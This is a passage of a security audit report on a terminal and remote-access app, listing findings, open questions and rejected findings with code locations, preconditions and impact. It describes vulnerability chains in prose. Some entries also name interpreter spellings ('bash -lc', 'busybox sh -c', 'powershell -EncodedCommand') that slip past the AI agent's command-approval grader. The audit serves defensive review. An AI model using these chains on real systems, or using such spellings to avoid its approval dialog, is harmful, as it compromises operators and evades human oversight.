| F-f8ef075b7c | 中 | `app_terminal.go:1724` | AcceptHostKeyOnce / AcceptHostKeyChange accept any key the renderer names, so a host identity change is accepted with no user decision | Renderer script execution, plus a network attacker able to answer the connection with the key it names. | The credentials typed at login and the whole session for a pinned host, and — through AcceptHostKeyChange — a permanently wrong pin that outlives the renderer repair. |
| F-dec2fcb861 | 中 | `backend/localsrv/s3.go:500` | S3 CopyObject does not confine its source to the served root | A symlink inside the served S3 root that points outside it, created by the operator or a local process rather than by the S3 API. | Reading any file the backend process can read outside the served root, by copying it into an object under a bucket the client controls and downloading it. |
| F-5431c31830 | 中 | `backend/localsrv/ssh.go:57` | SSH listener limits password attempts per connection only | A weak or leaked operator password for the SSH server that the guessing budget can reach. | An interactive local shell on the operator's machine with the operator's authority: the credential vault, every saved connection and the local filesystem. |
| X-cbcbee837a | 中 | `build/android/app/src/main/java/com/wails/app/WailsPathHandler.java:55` | Android WebView serves the app bundle without the CSP the desktop asset server stamps, so the renderer runs with no policy layer | a bypass of sanitizeRenderedHtml/renderMarkdownHtml (the regex sanitizer the repository itself calls non-authoritative) | arbitrary script in the app origin on Android with the wails JS bridge, i.e. every exported Go binding: terminal execution, local and remote file read/write, stored credentials |
| X-a9dec50c29 | 中 | `cmd/uniterm-gateway/main.go:570` | Plaintext login-password cache is keyed only by username and survives deletion, so a re-created account's worker unlocks with the previous owner's master passwo | A session token issued to the deleted account that is still accepted after re-creation (X-d5c86588e8): a fresh login of the new owner overwrites gw.passwords[name] with their own password before any worker is spawned, so the stale entry cannot be reached by any legitimate request path. | The old master password as the decryption key of the new account's workspace, i.e. the previous owner's stored connections, keys, TOTP seeds and model keys decrypted for the old token holder, and everything the new owner saves afterwards encrypted under that old key. |
| F-cbe12eb302 | 低 | `app_terminal.go:891` | Raw file read bindings follow symlinks inside a lexically granted directory | an existing symlink or junction inside a directory the operator granted that resolves outside it (the read bindings and the renderer cannot create one; zmodem receive writes regular files only). | read access to the content and size of files outside the granted directory (SSH private keys, credential files), through os.ReadFile/os.Open following the link. |
| X-bd68deb568 | 低 | `backend/ai/mcp/tools.go:62` | The MCP output-polling tool is registered without the token scope check, so a token without the exec class reads command output | A command id belonging to another client's exec_command — a leak of that id, or a token whose scope was narrowed to 'files' after its own agent had started commands. | The stored stdout/stderr and exit status of that command, i.e. session content the token's declared capability classes do not cover. |
| X-25be8b72ec | 低 | `backend/credentials/store.go:216` | Credential unlock verifies the master password with no attempt counter, and no route that checks the same secret shares a limit | a caller other than the tenant's own authenticated browser session reaching the worker's bound methods (the unauthenticated worker method surface reported in X-e43059a017 / X-2475a87f4a), or script execution inside the desktop webview | unbounded guessing of the master password — in server mode the tenant's login password — and therefore the key to every stored credential of that data directory |
| F-d6440087c8 | 低 | `backend/session/container_file_session.go:886` | Container upload dereferences symlinks inside the local tree | A way to plant a symlink that escapes the chosen directory without already having that user's read access (the app rejects symlink creation from archives and downloads), plus an upload destination the planter can read. | The contents of local files outside the selected directory, sent to the remote container. |
| F-433bb941fb | 低 | `backend/update/checker.go:172` | Renderer-supplied update `source` is joined into the release-cache file path without an allow-list | a renderer script-execution defect (CSP bypass / HTML-injection sink in the webview) that lets attacker code call App.CheckForUpdate | create/overwrite any .json file and create directories anywhere the operator's account can write, without a file grant and without leaving the config directory |
| X-ae76571b8e | 低 | `frontend/src/components/BaseTerminal.vue:1939` | Multi-line paste confirmation covers the app's own paste commands but not xterm's native paste path into onData, so extra lines reach the PTY without the dialog | A paste gesture the component leaves to the webview that still fires xterm's DOM paste listener (WKWebView's own paste, an OS/Edit-menu paste, a text drop onto the terminal), because the app intercepts Cmd+V, right-click, middle-click and Ctrl+Shift+V, swallows the WebView context menu, and sends plain Ctrl+V as ^V. | Multi-line clipboard text written to the session PTY line by line, i.e. commands executed on the operator's remote host with that session's privileges, with no multi-line confirmation. |

- **X-41abf2bf10**：ListMCPClients returns the store's declared secret fields (filestore.go:70: clients.*.headers.*, clients.*.env.*) decrypted and unblanked, with no presence flags, unlike redactConnections and maskAIModelKeys; the header half is already in the renderer by design, so the added gain is the env map and any client's headers, reachable only once a script runs in the webview.
- **F-f55416b854**：All four call sites invoke only confineLocalPath, which returns the path unchanged when `!serverMode` (app_confine.go:52-56), so requireFileGrant is never consulted; every sibling raw file binding (app_terminal.go, app_ai.go, app.go) gates on it. The gain requires the renderer foothold first.
- **F-f8ef075b7c**：The App bindings forward the four values unchanged, the session layer keeps no record of the (host, port, keyType, newKeyB64) it emitted in `session:hostkey-changed`, and AcceptHostKeyChange replaces the known_hosts entry with whatever key the caller supplies. The comment at hostkey.go:353 ("the grant is bound to the exact key displayed in the dialog") is enforced only by the renderer, so the host-identity decision is not verifiable by the backend.
- **F-dec2fcb861**：handleCopyObject derives srcBd and validates the source only through objectPath against srcBd (s3.go:500,505) and never applies resolveWithinRoot(root, srcBd) the way the destination bucket is checked at s3.go:167, and copyFile at s3.go:572 follows links; the deciding condition is a symlink the attacker cannot create through this service.
- **F-5431c31830**：ssh.go:57 sets MaxAuthTries: 3, which the ssh package counts per connection only, and nothing in the package counts failures per source or globally (ftp.go:216-227 has the same per-session counter); the weakness needs a guessable password, so it is a primitive, and the 300 ms delay is per connection only.
- **X-cbcbee837a**：The absence is verified — nothing in build/android sets a CSP or nosniff and the Go-side middleware is dropped at the Java WebViewResourceResponse — but the claimed execution needs a sanitizer bypass that the finding presumes rather than shows, so this is a primitive at medium, not a confirmed XSS.
- **X-a9dec50c29**：getOrSpawnWorker reads `gw.cachedPassword(username, forwardPassword)` keyed on the name alone (main.go:570) and passes it as UNITERM_MASTER_PASSWORD (main.go:585), while handleDeleteUser leaves gw.passwords[target] in place — the file contains no delete(gw.passwords) at all — so the stale credential survives deletion and is re-delivered to the next account with that name; on its own this is retention of a stale plaintext secret, and the exploit needs the token reuse.
- **F-cbe12eb302**：ReadFileBase64/FileSize/ReadFileChunkBase64 use only requireFileGrant, whose containment is lexical (file_grants.go:58-75), and confineLocalPath is a no-op on desktop (app_confine.go:52), so the OS call follows a link out of the granted directory; the sibling local-pane bindings do re-check after resolution (app_file_transfer.go:182 resolveGrantedLocalPath), which is the control missing on this path.
- **X-bd68deb568**：get_command_output is registered without scoped(ScopeExec, ...) (tools.go:55-58) although every sibling exec tool has it, and the handler performs no scope or ownership check (tools.go:260-281); the reachable gain is bounded only by the unguessable command id.
- **X-25be8b72ec**：Store.Unlock answers right/wrong with no counter, delay, lockout or notification, and no other route that checks the same secret shares a limit; alone the weakness is a missing limit, since a tenant's own browser already holds the tenant's own access.
- **F-d6440087c8**：tarWalkInto walks with filepath.WalkDir without filtering os.ModeSymlink (container_file_session.go:853) and tarWalkFile opens the path with os.Open (container_file_session.go:886), while the download path in the same file and the local copy path in sftp_session.go deliberately use Lstat, so the escape is real but needs the pre-planted link.
- **F-433bb941fb**：Every step exists and no allow-list is applied: Check replaces only the empty string (checker.go:589-591) and cachePath joins the raw source into a path (checker.go:172), which loadCache/saveCache then read and write (checker.go:180, 199, 201); the remaining obstacle is reaching the binding at all, which needs a script-execution defect in the renderer, and the effect stays inside the operator's own account.
- **X-ae76571b8e**：confirmMultilinePaste is consulted only in pasteToSession and pasteToTerminal, while the onData path writes the same bytes to the PTY unchecked and xterm's own listener (which calls triggerDataEvent -> onData) is left in place; the component's own comment acknowledges that native paste travels this route.

---

## 6. 待 owner 核实的事实

这些条目**无法在本仓库内判定**（取决于依赖源码、部署配置或另一个服务）。owner 需要逐条确认；确认为「有利攻击者」时按对应问题升级处理。

| ID | 位置 | 待判定的问题 | 决定它的事实 |
|---|---|---|---|
| N-u033 | `backend/session/local_admin_broker_windows.go:133` | (6) elevatedTrustedRoots builds its roots from the broker's environment (local_admin_broker_windows.go:125-141); whether that environment can be influenced by a same-user process is not decided by any line in this repository. | Whether a same-user medium-integrity process can place an attacker-controlled directory into the environment block (for example ProgramFiles/ProgramW6432 via HKCU\Environment or by writing the app's PEB) that the runas-elevated broker inherits, since elevatedTrustedRoots reads os.Getenv("ProgramFiles") etc.; readable in the Windows documentation of ShellExecuteEx/runas environment inheritance and per-user environment precedence, plus the broker launch at backend/session/local_admin_windows.go:272-322. |
| O-005 | `backend/session/x11.go:162` | VcXsrv is started with only ":<n>" and "-clipboard" (x11.go:162), so if its defaults are to listen on TCP 6000+N on every interface and to accept clients without a MIT-MAGIC-COOKIE-1, a LAN host or any local process can read and inject into the operator's X display. | VcXsrv's default TCP listen address and whether it enforces MIT-MAGIC-COOKIE-1 / host access control when started as `vcxsrv.exe :<n> -clipboard` with no -auth file; readable in the bundled VcXsrv package (vcxsrv.exe from the VcXsrv X server distribution shipped by the Windows build, behaviour of Xtrans/X11 access control at startup) and the XLaunch defaults it documents, neither of which is in this tree. |
| N-u054 | `build/android/app/build.gradle:87` | androidx.security:security-crypto:1.1.0-alpha06 is an alpha crypto dependency that may carry a reachable defect, but no missing control could be tied to it. | whether the androidx.security:security-crypto 1.1.0-alpha06 build (EncryptedSharedPreferences/MasterKey used at build/android/app/src/main/java/com/wails/app/WailsBridge.java:772-777) contains a defect reachable from that use; the library source is not in the repository. |
| C-1-s018 | `backend/session/local_admin_broker_windows.go:447` | The broker validates the shell through a different resolver than the one the spawn uses: elevatedSpawnRefusal canonicalizes the first token with exec.LookPath/filepath.Abs (local_admin_broker_windows.go:291) and then hands the raw string to conpty.Start (local_admin_broker_windows.go:447), so a bare name such as `cmd.exe` in an admin:// connection could be re-resolved by the Win32 search order (application directory, current directory, System32, Windows, PATH) to a user-planted binary that the trusted-root check never saw. | The body of conpty.Start in github.com/UserExistsError/conpty (module cache, not in the repository): whether it calls CreateProcess with lpApplicationName = NULL and the unmodified command line, which would let Win32 re-resolve a bare first token from the current/application directory while resolveElevatedExe (:291) only ever looked at PATH. |
| C-1-p001 | `app_ai.go:2828` | Registering the webp decoder at app_ai.go:22 makes image.DecodeConfig parse attacker-chosen webp bytes; if webp.DecodeConfig reads or allocates in proportion to the dimensions its header declares, the byte cap at app_ai.go:2817 does not bound that work and the pixel cap at app_ai.go:2832 only sees the value after it has already been returned. | golang.org/x/image v0.48.0, webp.DecodeConfig (entered through image.DecodeConfig): whether it returns after parsing only the RIFF/VP8X/ALPH/VP8L chunk headers, or decodes or allocates pixel data for the frame the header declares. |
| C-2-p001 | `app_ai.go:2828` | A crafted image header can panic inside image.DecodeConfig; anthropicImageBlockToDataURL and its callers (app_ai.go:2876, 733, 1359) have no recover, so the panic escapes the ChatCompletion binding and takes down the whole backend process - the operator's app in the desktop build, or a shared worker that serves several tenants in the -tags server build. | golang.org/x/image v0.48.0, webp.DecodeConfig: whether a malformed VP8X/ALPH/VP8L or truncated RIFF header can panic or loop before returning a config. |
| C-1-p002 | `backend/session/vnc_proxy.go:227` | The VNC and RDP proxy WebSocket upgrades set no read limit, so one client message can allocate a buffer of the size the peer declares. | github.com/gorilla/websocket v1.5.4-0.20240701034025-d67f41855da4, (*Conn).SetReadLimit / (*Conn).ReadMessage / (*Conn).NextReader and the default of the unexported readLimit field: whether an unset limit means 'no limit' (the whole message, fragments included, is buffered) or a built-in cap. |
| C-1-p003 | `backend/session/tunnel_forward.go:537` | The first-hop SOCKS5 dial (dialFirstHopContext, tunnel_forward.go:533-537) relies on the caller's context to bound the SOCKS5 negotiation: on the tunnel-start path the attempt ctx carries a 30 s deadline (tunnel_forward.go:124, comment: 'Bound proxy negotiation ...'), but x/net/proxy is never given a read deadline of its own, so whether a stalled upstream proxy is bounded depends on the library applying ctx.Deadline() to the proxy connection it created. | golang.org/x/net v0.64.0, package proxy (SOCKS5 -> x/net/internal/socks Dialer.DialContext): whether the SOCKS5 method-selection / RFC 1928 reply reads take their deadline from ctx.Deadline() (and only from it, since SOCKS5 does not set Dialer.Timeout from the forward dialer), and whether a ctx cancellation aborts and closes the proxy connection. |
| C-2-p003 | `app_webproxy.go:65` | On the ExitDialer path the same SOCKS5 dial is given a context with no deadline at all (app_webproxy.go:65 builds context.WithCancel(context.Background())), so a hostile or stalled upstream SOCKS5 proxy can hold WebProxyStart forever unless x/net/proxy applies an internal bound of its own. | golang.org/x/net v0.64.0, proxy.SOCKS5 / x/net/internal/socks DialContext: whether any handshake deadline exists when the context carries no deadline and the forward net.Dialer has only a connect Timeout, and whether the negotiation read observes cancellation. |
| C-1-h002 | `go.mod:153` | The fork-advisory scan misses an advisory that affects the code actually compiled, because OSV is queried at the require version (v0.60.0) while the built module is the ys-ll/crypto fork whose baseline is v0.59.0 | Whether the OSV database lists any golang.org/x/crypto (or wails/v3) advisory whose fixed version is <= v0.59.0 / v3.1.0 — i.e. whether the skipped query hides a real reachable advisory today, as opposed to only weakening future coverage. Readable at api.osv.dev for package golang.org/x/crypto at version v0.59.0. |
| N-u054 | `build/android/app/build.gradle:87` | (5) androidx.security:security-crypto:1.1.0-alpha06 is an alpha crypto dependency that may carry a reachable defect, but no missing control could be tied to it. | Whether androidx.security:security-crypto:1.1.0-alpha06 (EncryptedSharedPreferences/MasterKey as used at build/android/app/src/main/java/com/wails/app/WailsBridge.java:772-777) contains a defect reachable from that use; readable in the AndroidX security-crypto 1.1.0-alpha06 sources (EncryptedSharedPreferences, MasterKey, EncryptedFile) as resolved by Gradle for build/android/app/build.gradle:87. |
| C-1-c001 | `build/android/app/src/main/java/com/wails/app/MainActivity.java:301` | A remote web page framed inside the Android WebView (the embedded browser tab) can call window.wails and therefore every @JavascriptInterface method: wails.invoke (all Go bindings), wails.saveDocument and the rest. | Whether Android WebView exposes an addJavascriptInterface object to subframes whose origin differs from the top-level page — platform behaviour, not present in this repository. It decides the first link of every finding below. |
| C-1-g003 | `build/android/app/src/main/java/com/wails/app/MainActivity.java:237` | E004-24 (ANY /wails/{runtimePath}): the in-webview Wails runtime asset path is gated only on the TARGET host (wails.localhost) and answers with Access-Control-Allow-Origin: * and no requester-origin or frame check, so a hostile page running in the embedded-browser iframe (cross-origin to wails.localhost) can call the Wails runtime API and read its JSON reply. Recorded as unresolved because what the runtime actually answers to a body-less, header-less request is not in this repository. Note that fixing the frame bridge finding F-d59378343d (MainActivity.java:301) does not close this channel. | Whether the Wails Android asset server (nativeServeAsset -> the asset server of github.com/ys-ll/wails/v3 v3.0.0-20261206115539-acaf3ebf459e, replaced in go.mod:155) answers any state-changing or data-returning runtime operation on a GET with no request body and no request headers, and whether the /wails/runtime handler it exposes validates a caller origin itself. Read it in that module's android asset server, not in this repository. |
| C-1-g007 | `cmd/uniterm-gateway/main.go:1205` | The group's state changes run over the gateway's cookie-authenticated browser session with no Origin / Sec-Fetch-Site / CSRF-token check, so a cross-site page could drive them (e.g. SidebarPanels.vue:1631 connection edit, TmuxSessionSidebar.vue:444 kill, SettingsTab.vue:2284 master-password change). | The HTTP method of the Wails v3 binding call under /wails/runtime. If it is a non-GET request, SameSite=Lax at cmd/uniterm-gateway/main.go:1205 makes the browser withhold the cookie on a cross-site request and there is no defect; if any binding call is reachable by a top-level GET navigation (which does carry a Lax cookie), every state change in this group is cross-site triggerable. The runtime is served by the replaced module github.com/ys-ll/wails/v3 (go.mod:155), which is not in this repository and cannot be read here. |
| C-1-g023 | `cmd/uniterm-gateway/main.go:554` | Two accounts whose names differ only in case ("Alice", "alice") both pass validUsernameRe and are distinct keys of gw.users, but getOrSpawnWorker derives the tenant root as filepath.Join(dataRoot, "users", username), so on a case-insensitive volume both principals share one home/config/data/cache tree and one credential store — a tenant reads and overwrites another tenant's connections, known_hosts, notes and terminal recordings. | Whether the deployment runs uniterm-gateway on a case-insensitive filesystem (a Windows or macOS host, or a case-insensitive volume backed dataRoot). The documented deployment (guide/*/getting-started.md, deploy/docker/docker-compose.yml) is a Linux container, where ext4/overlayfs are case-sensitive and the path is not triggerable; the deciding fact lives outside this repository. |
| X-e4389d07cb | `` |  | The Android WebView exposes the injected JavaScript interface to subframes of a foreign origin (platform behaviour outside this repository; see resolution C-1). |
| X-39e51c9820 | `` |  | The Android WebView exposes the injected JavaScript interface to subframes of a foreign origin (platform behaviour outside this repository; see resolution C-1). |
| X-0484996c73 | `` |  | The Wails v3 server answers binding/runtime calls on its loopback port without the gateway's session cookie, and a tenant-reachable HTTP client can be aimed at 127.0.0.1:<port>. |
| X-f0985f8e82 | `` |  | The deployment runs tenant workers as sibling processes in the same network namespace and user as the gateway (as deploy/docker/docker-compose.yml does with one container) and a tenant can start a listener there. |
| X-fd5d4ad9a7 | `` |  | the operator is on a network path with an attacker when the imported FTP connection is opened, or the export is replayed by a third-party operator onto a machine that then reaches the real FTP host |
| X-83de02c548 | `` |  | a gateway administrator re-creates an account with the same username during the 24 h lifetime of the deleted account's session token |
| X-ad580d3cfb | `` |  | the deleted account's data directory is kept (purge is not requested, which is the default) and the same username is re-created while the gateway process is running |
| F-615452d31a | `` |  | the -tags server binary is started without cmd/uniterm-gateway, which always sets UNITERM_WORKER_TOKEN and WAILS_SERVER_HOST=127.0.0.1 (cmd/uniterm-gateway/main.go:580-584), and the worker's port is reachable by the attacker. |
| X-1b5fc9825a | `` |  | The Android WebView exposes the injected JavaScript interface to subframes of a foreign origin (platform behaviour outside this repository; see resolution C-1). |
| X-2475a87f4a | `` |  | The worker is started without the gateway or with WAILS_SERVER_HOST overridden, and the Wails v3 binding endpoint (dependency) does not authenticate the caller on its own. |
| F-fe832495af | `` |  | The ssh library used here (Session.Output) buffers the whole remote stream without a size cap and does not itself bound the wait, and the forked x/crypto module recorded at docs/dev/2026-10-18-security-audit-findings.md:643 adds no such cap. |
| X-c0df818650 | `` |  | The Android WebView exposes the injected JavaScript interface to subframes of a foreign origin (platform behaviour outside this repository; see resolution C-1). |
| X-ff7b574e43 | `` |  | the victim's browser reaches the gateway through an origin on the same registrable site as the gateway (a sibling subdomain the attacker can serve content from, or any origin the deployment places there), so SameSite=Lax does not stop the cross-origin request. |
| X-0d2bb3f526 | `` |  | The OS handler that Browser.OpenURL invokes acts on a `file://` or registered-protocol URI (launching a file or a handler) instead of refusing it or opening it inertly. |
| F-43902a8a88 | `` |  | The FTP control listener binds an interface reachable by other LAN hosts on the operator's network. |
| F-0cc4b7894e | `` |  | The session's terminal driver translates CR to NL (ICRNL, the default on Linux PTYs, and the ConPTY behaviour on Windows), so the text after the CR runs as a second command line. |
| F-559b136e01 | `` |  | The operator opens the exported CSV in a spreadsheet application that evaluates cell formulas (Excel, LibreOffice) without blocking formulas, DDE or external links. |
| F-3eca87f6c1 | `` |  | the umask of the operator's session leaves the socket connectable by other local processes, or another process of the same user is present on the machine |
| F-de2d91e144 | `` |  | The app is started in a context where os.UserHomeDir() fails (HOME/USERPROFILE unset), for example a service or container entry point. |
| F-ae3ae0b175 | `` |  | the deployment's temporary directory is reachable by other local users (TMPDIR unset or pointing at a shared directory) and /usr/bin/kcc creates the destination with a mode wider than 0600 or follows a symlink already present at that name. |
| F-fc05ba1390 | `` |  | The server build is deployed with clients that the method policy admits to the GroupTenantFiles and GroupTenantStore groups, and the tenant can place or find a file larger than the process can hold inside a granted, confined directory. |
| F-f0bcb0779f | `` |  | The deployed MCP token the attacker holds carries the exec capability class and the MCP approval policy is confirm_write or looser, so read-class commands run without a dialog. |
| X-866b76c1c9 | `` |  | The gateway worker container or its host provides a keyring store that persists the vault key at rest, so keychain mode succeeds instead of failing closed. |
| X-143644141d | `` |  | The pinned @xterm/addon-web-links 0.12.0 hands a non-http(s) URI (an OSC 8 hyperlink or a custom matcher match) to the activate callback that forwards it to openExternalUrl. |
| X-f54312cbe6 | `` |  | The webview engine allocates the requested canvas back-buffer up to its per-canvas limit (Chromium: 16384 px per side, about 1 GiB RGBA) instead of refusing the allocation. |
| X-00fbe152ca | `` |  | golang.org/x/net v0.64.0 proxy.SOCKS5 leaves the SOCKS5 negotiation read unbounded when the context carries no deadline (see resolution C-2). |

---

## 7. 已驳回与非安全问题（勿重复上报）

二次核查已排除。**修代码时不要因为看到这几处可疑就改**；如果改动后理由不再成立（例如前置的租户隔离被去掉），需要重新评估。

| ID | 位置 | 标题 | 结论 | 理由 |
|---|---|---|---|---|
| F-ac20359605 | `backend/sync/platform_linux.go:65` | Server variant: sync metadata (sync-config.json, staging clone) lives in a process-global directory shared by every tenant | 已驳回 | The premise is wrong: the server build spawns one worker process per user with `HOME`, `XDG_CONFIG_HOME`, `XDG_DATA_HOME` and `XDG_CACHE_HOME` pointed at `<dataRoot>/users/<name>/{home,config,data,cache}` (and USERPROFILE/APPDATA on Windows), so `os.UserConfigDir()/uniTerm` that syncMetaDir builds is per-tenant, not process-global. A tenant's SyncConfigureRemote can only repoint and wipe its own sync metadata. |
| F-e6f988758f | `.github/workflows/build.yml:577` | Tag or branch name interpolated into the docker job's shell script, giving command execution next to the Docker Hub credentials | 已驳回 | The interpolation at build.yml:577 is real and inconsistent with the two sibling steps that pass `ref_name` through `env:`, but the principal who supplies it is a repository writer whose tag chooses the commit the job checks out and builds. Nothing is added to what that principal can already do — an arbitrary Dockerfile at the tagged commit already yields an attacker image under the Docker Hub credentials. |
| F-7fcf0ff7ea | `backend/ai/mcp/risk.go:440` | Interpreter code flags are matched exactly, so `bash -lc`, `powershell -EncodedCommand`, `node -p` grade `write` and skip the dialog under `confirm_dangerous` | 已驳回 | The flag gap itself is real (`hardNestedSnippets` matches only the verbatim `-c`/`-e`/`--eval` spellings for the heads in `evalFlagHeads`), but the gain is nil: `classifySegment` grades every head outside the read allowlist as write and `gateExec` prompts under confirm_dangerous only for dangerous, so the same party already executes arbitrary code silently by any unlisted head (e.g. `busybox sh -c`, `awk`, `php -r`); the policy the operator chose approves write-class commands by design. |
| F-5d2c99d443 | `backend/session/tunnel_forward.go:296` | Loopback dynamic (SOCKS5) tunnel listener has no token or caller authentication | 已驳回 | The credential-free case is the documented purpose of a loopback dynamic forward (a SOCKS proxy for other local applications), the code enforces the exposure boundary that actually matters (non-loopback binds need credentials or socksAllowUnauthenticated), and an optional credential control exists; a per-listen token would break the documented use, so no control is missing. |
| F-1fdeed5d01 | `backend/database/engine.go:233` | dm statements run with no deadline, so the 30 s bound of I3 does not apply and a stalled server pins pool connections | 已驳回 | dbCtx's dm exemption is deliberate and documented in code (driver nil-deref on deadline contexts, driver not context-aware), is pinned by the dm test and by provider_dm.go being left out of the DB-11 provider list, and the finding only shows that the comment's fallback sentence about ConnMaxLifetime is inaccurate — it does not show any deadline this code could apply, so the gain over `before` is nothing. |
| F-2e5981d8e7 | `backend/database/provider_gbase8s.go:429` | gbase8s catalog helpers concatenate the database name into SQL without quoting it | 已驳回 | The raw concatenation is real - gbase8sPrimaryColumns/gbase8sIndexes build "dbName + ":" + n" at provider_gbase8s.go:429 and :482 instead of using qualifyDb (:88) - but the injected text can only reshape a catalog SELECT on the connection whose SQL the same principal can already write through ExecuteQuery, so no capability, tenant or data is added. |
| F-5eb177dddd | `backend/database/provider_gbase8s.go:605` | gbase8s AddColumn/ModifyColumn interpolate the free-text column type without the shared type guard | 已驳回 | The gap is real - gbase8s columnDefSQL interpolates col.Type unvalidated (provider_gbase8s.go:605) and AddColumn/ModifyColumn (:587, :592) never call safeColumnTypeFor, which every sibling dialect does (provider_mysql.go:524, provider_oracle.go:510, provider_sqlserver.go:752, provider_postgres.go:754) - but the injected statement lands on the connection the same caller can already drive with arbitrary SQL, so there is no gain. |
| F-3b33319d5b | `backend/database/safeident.go:49` | SafeDefaultLiteral accepts any text starting with LOCALTIME / LOCALTIMESTAMP / CURRENT_TIMESTAMP(, so the value reaches the DDL unquoted | 已驳回 | The loose prefix tests are real (safeident.go:47-49 accept any text starting with CURRENT_TIMESTAMP(, LOCALTIMESTAMP or LOCALTIME, so RenderDefaultLiteral returns it unquoted at :190-192), and that text does reach the DDL batch (provider_sqlserver.go:1040, :843-845). But the batch runs on the same connection and credentials the caller can already send arbitrary SQL to, so the weak whitelist adds no capability for any principal that can reach it. |
| F-9628c77302 | `backend/session/ssh_config.go:58` | Default SSH algorithm set offers broken algorithms (1024-bit DH group1, 3DES, hmac-sha1-96, ssh-dss) | 已驳回 | The legacy entries are the documented, deliberate compatible default (code comments cite the legacy-device issues, CHANGELOG documents 'compatible (default)' plus a secure preset that the connection form exposes), so the behaviour is intended and operator-controlled; the stated impact also overstates it, since 3DES, hmac-sha1-96 and DSA are not practically broken and only group1 needs a state-level observer. |
| F-a3daf1a480 | `backend/sync/sync_service.go:1368` | ChangePassword installs the new sync key in the keychain before the push succeeds, unlike the snapshot rotation | 已驳回 | The claimed evidence does not hold: the guard at sync_service.go:313 calls verifyDecryption(s.repoPath, key), i.e. it decrypts the local clone, which ChangePassword has already rewritten under newKey (rotation loop before the salt write and the commit); a failed push therefore leaves a self-consistent local state that the next Sync pushes, not a permanent password_mismatch. |
| F-b482a22de3 | `backend/webproxy/webproxy.go:824` | One-shot popup storage handoff is re-injected into every rewritten HTML response | 非安全问题 | The defect is real (currentStoragePayload at webproxy.go:276 returns the payload without clearing it and injectPageScript at webproxy.go:823-826 never consumes it, contrary to the comment at webproxy.go:273-275), but its effect is confined to the popup's own storage and only reverts state the operator's own source page supplied. |
| F-71ac3639c1 | `frontend/src/services/k8sClient.ts:68` | A Kubernetes watch that ends on the server side leaves its renderer event listeners and handle registered | 已驳回 | The store keeps the handle in st.watch (k8sStore.ts:131/137) and unsubscribe() calls st.watch.stop(), which runs Events.Off(eventName) and Events.Off(endName) plus K8sStopWatch (k8sClient.ts:73-77), so a re-list after teardown starts from an empty registry and the callbacks are bounded by the number of live subscriptions; the same holds for the log-stream sibling, which the drawer stops through stopLogs(). |
| F-93b9eef836 | `backend/netscan/manager.go:54` | Stop cancels any scan id, and ids are a predictable counter | 已驳回 | The scan map is a field of one App instance (app.go:292) and the server build runs one dedicated worker per username (cmd/uniterm-gateway/main.go:503 and :626), so Stop(id) can only ever reach scans of the caller's own tenant; no cross-tenant scan exists in the map it cancels. |
| F-b191751f82 | `backend/session/desktop_probe.go:471` | SPICE connection test sends the stored password in cleartext on the plaintext port | 已驳回 | The cleartext ticket on the plaintext SPICE port is how this app's real session authenticates as well, so the probe adds a second occasion for the same attacker to learn the same secret by a path the design already gives them; it introduces no new exposure of the password. |
| F-cc9e66c0d1 | `backend/session/test_connection.go:381` | Redis sentinel reply selects the address that receives the saved Redis credentials | 已驳回 | Accepting MasterAddr() and dialing it with the connection's credentials is the Redis Sentinel contract and the code already does exactly that on the normal connect path (redis_session.go:230-234), so the probe adds no power the configured sentinel does not already have; a check against config.RedisSentinels would also break failover, which is the feature's whole purpose. |
| F-0bca4f28c5 | `build/android/app/src/main/java/com/wails/app/WailsBridge.java:260` | Bridge responses are built by string concatenation of an exception message, not JSON-encoded | 非安全问题 | The injected fields land in JSON that the same party who supplied the input parses, so breaking the envelope yields no privilege over that party; the native JNI implementation is not in this repository and nothing here shows another principal's text being placed into the message, so the only effect is a malformed error answer to the caller's own call. |
| F-05631004ae | `frontend/src/components/AISidebar.vue:1726` | `#`-reference dropdown locks a terminal by non-unique title instead of the panel id the operator picked | 非安全问题 | The title lookup at AISidebar.vue:1726 does discard the clicked row's id (the sibling tag menu passes p.id), but every panel it can resolve belongs to the same operator session, so the effect is a UI mis-selection inside the operator's own workspace rather than a gain for the party that supplied the name. |
| F-d8ac8ef674 | `frontend/src/components/RedisTabContent.vue:664` | Redis value editor has no request generation guard, so a late reply for a previous key is saved under the newly selected key | 已驳回 | The race is real (onSelectKey assigns stringValue/hashEntries/listEntries with no generation token, RedisTabContent.vue:664-702, and onSave writes under selectedKey.value at 711-745), but the input controller is the Redis server, which already owns both keys, so the gain over its existing power is nothing. |
| F-9c277b36c7 | `frontend/src/services/zmodemService.ts:960` | Remote ZMODEM filename is accepted when it is a Windows reserved device name | 非安全问题 | The missing reserved-device-name check makes the operator's own requested download silently not stored (a wrong result for the caller's own request); an AppendFileBase64 failure marks the transfer 'error' rather than completed, and nothing outside the chosen directory is touched, so there is no security effect. |
| F-78bce5753c | `frontend/src/utils/rdpClipboard.ts:96` | Local clipboard read-back written to the app log when a remote clipboard write does not match | 已驳回 | verifyLocalWrite returns at line 87-88 when bridge.readText is absent, and all three production call sites pass only read/publish/writeText (RDPTabContent.vue:579-604, VNCTabContent.vue:472-481, SPICETabContent.vue:339-348), with no log callback either, so describeText(actual) at line 96 and line 107 can never run. |
| F-5701650b50 | `main.go:7` | Process-wide //go:debug rsa1024min=0 accepts RSA keys below 1024 bits for SSH and TLS | 已驳回 | main.go:1-6 gives a written reason for exactly this trade-off (legacy devices ship 768-bit host keys and no per-connection setting can work around the failure), and the finding shows no default use that breaks it: hostkey.go still verifies and pins the key exactly, so the relaxation only makes a connection the operator configured possible, and the residual is a factorable key rather than a bypass of a control. |
| X-e776f948b2 | `app.go:3799` | A failed sync-secret rekey rolls every store back to the old key after the new salt has been written to credentials.meta, leaving the vault unopenable | 非安全问题 | The inconsistency is real — the recovery at app.go:3798-3799 re-encrypts the stores under oldKey while credentials.meta keeps the new salt (cs.Rekey at app.go:3788) — but it is a self-inflicted data-loss bug in the operator's own vault, triggered by an environmental write failure after the operator's own request; no other principal gains data, access or a session. |
| X-994f1f70eb | `backend/database/executor.go:259` | MySQL table export quotes cell values without escaping backslashes, so a hostile server injects SQL into the dump | 已驳回 | DumpTable scans cells into `any` with go-sql-driver/mysql, which yields []byte for text columns and time.Time for date/time under parseTime, so quoteSQLValue takes its []byte branch and emits `_binary 0x…` hex (executor.go:245-251); the single-quote-doubling string branch is unreachable from cell data, so a trailing backslash can never open a literal. |
| X-f723afc792 | `frontend/src/services/agent.ts:383` | Combined interpreter flags (`bash -lc`, `powershell -EncodedCommand`) never reach the dangerous grade, so confirm_dangerous skips the dialog | 已驳回 | The bundled-flag gap is real in hardNestedSnippets, but the same destructive command already runs with no dialog under confirm_dangerous through any write-graded spelling (awk system(), a script run by bash/python), so the defect adds no capability; in confirm_write the command still prompts because it grades write. |
